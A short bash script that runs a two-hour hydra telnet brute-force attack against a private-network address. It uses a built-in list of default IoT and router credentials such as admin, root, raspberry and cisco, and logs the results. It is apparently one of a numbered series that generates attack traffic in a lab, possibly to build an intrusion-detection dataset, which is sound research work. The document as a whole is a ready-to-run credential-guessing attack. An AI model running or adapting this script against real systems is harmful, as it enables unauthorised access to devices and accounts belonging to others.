#!/bin/bash
TARGET="192.168.1.215"
DURATION=7200  # 2 hours
LOG_FILE="logs/attack_03_telnet_brute_$(date +%Y%m%d_%H%M%S).log"

echo "=========================================" | tee $LOG_FILE
echo "Attack 3: Telnet Brute Force (2 hours)" | tee -a $LOG_FILE
echo "VM IP: $(hostname -I | awk '{print $1}')" | tee -a $LOG_FILE
echo "Target: $TARGET:23" | tee -a $LOG_FILE
echo "Start: $(date)" | tee -a $LOG_FILE
echo "=========================================" | tee -a $LOG_FILE

cat > /tmp/telnet_wordlist.txt << INNER_EOF
admin
root
guest
user
iot
device
sensor
raspberry
password
123456
default
support
telnet
cisco
INNER_EOF

START=$(date +%s)

timeout $DURATION hydra \
    -L /tmp/telnet_wordlist.txt \
    -P /tmp/telnet_wordlist.txt \
    -t 8 \
    -v \
    telnet://$TARGET \
    2>&1 | tee -a $LOG_FILE

END=$(date +%s)
ACTUAL=$((END - START))

echo "$(date '+%Y-%m-%d %H:%M:%S'),telnet_brute_force,$TARGET,23,$ACTUAL,completed" >> logs/attack_log.csv
echo "Complete: $(date) - Duration: $ACTUAL sec" | tee -a $LOG_FILE
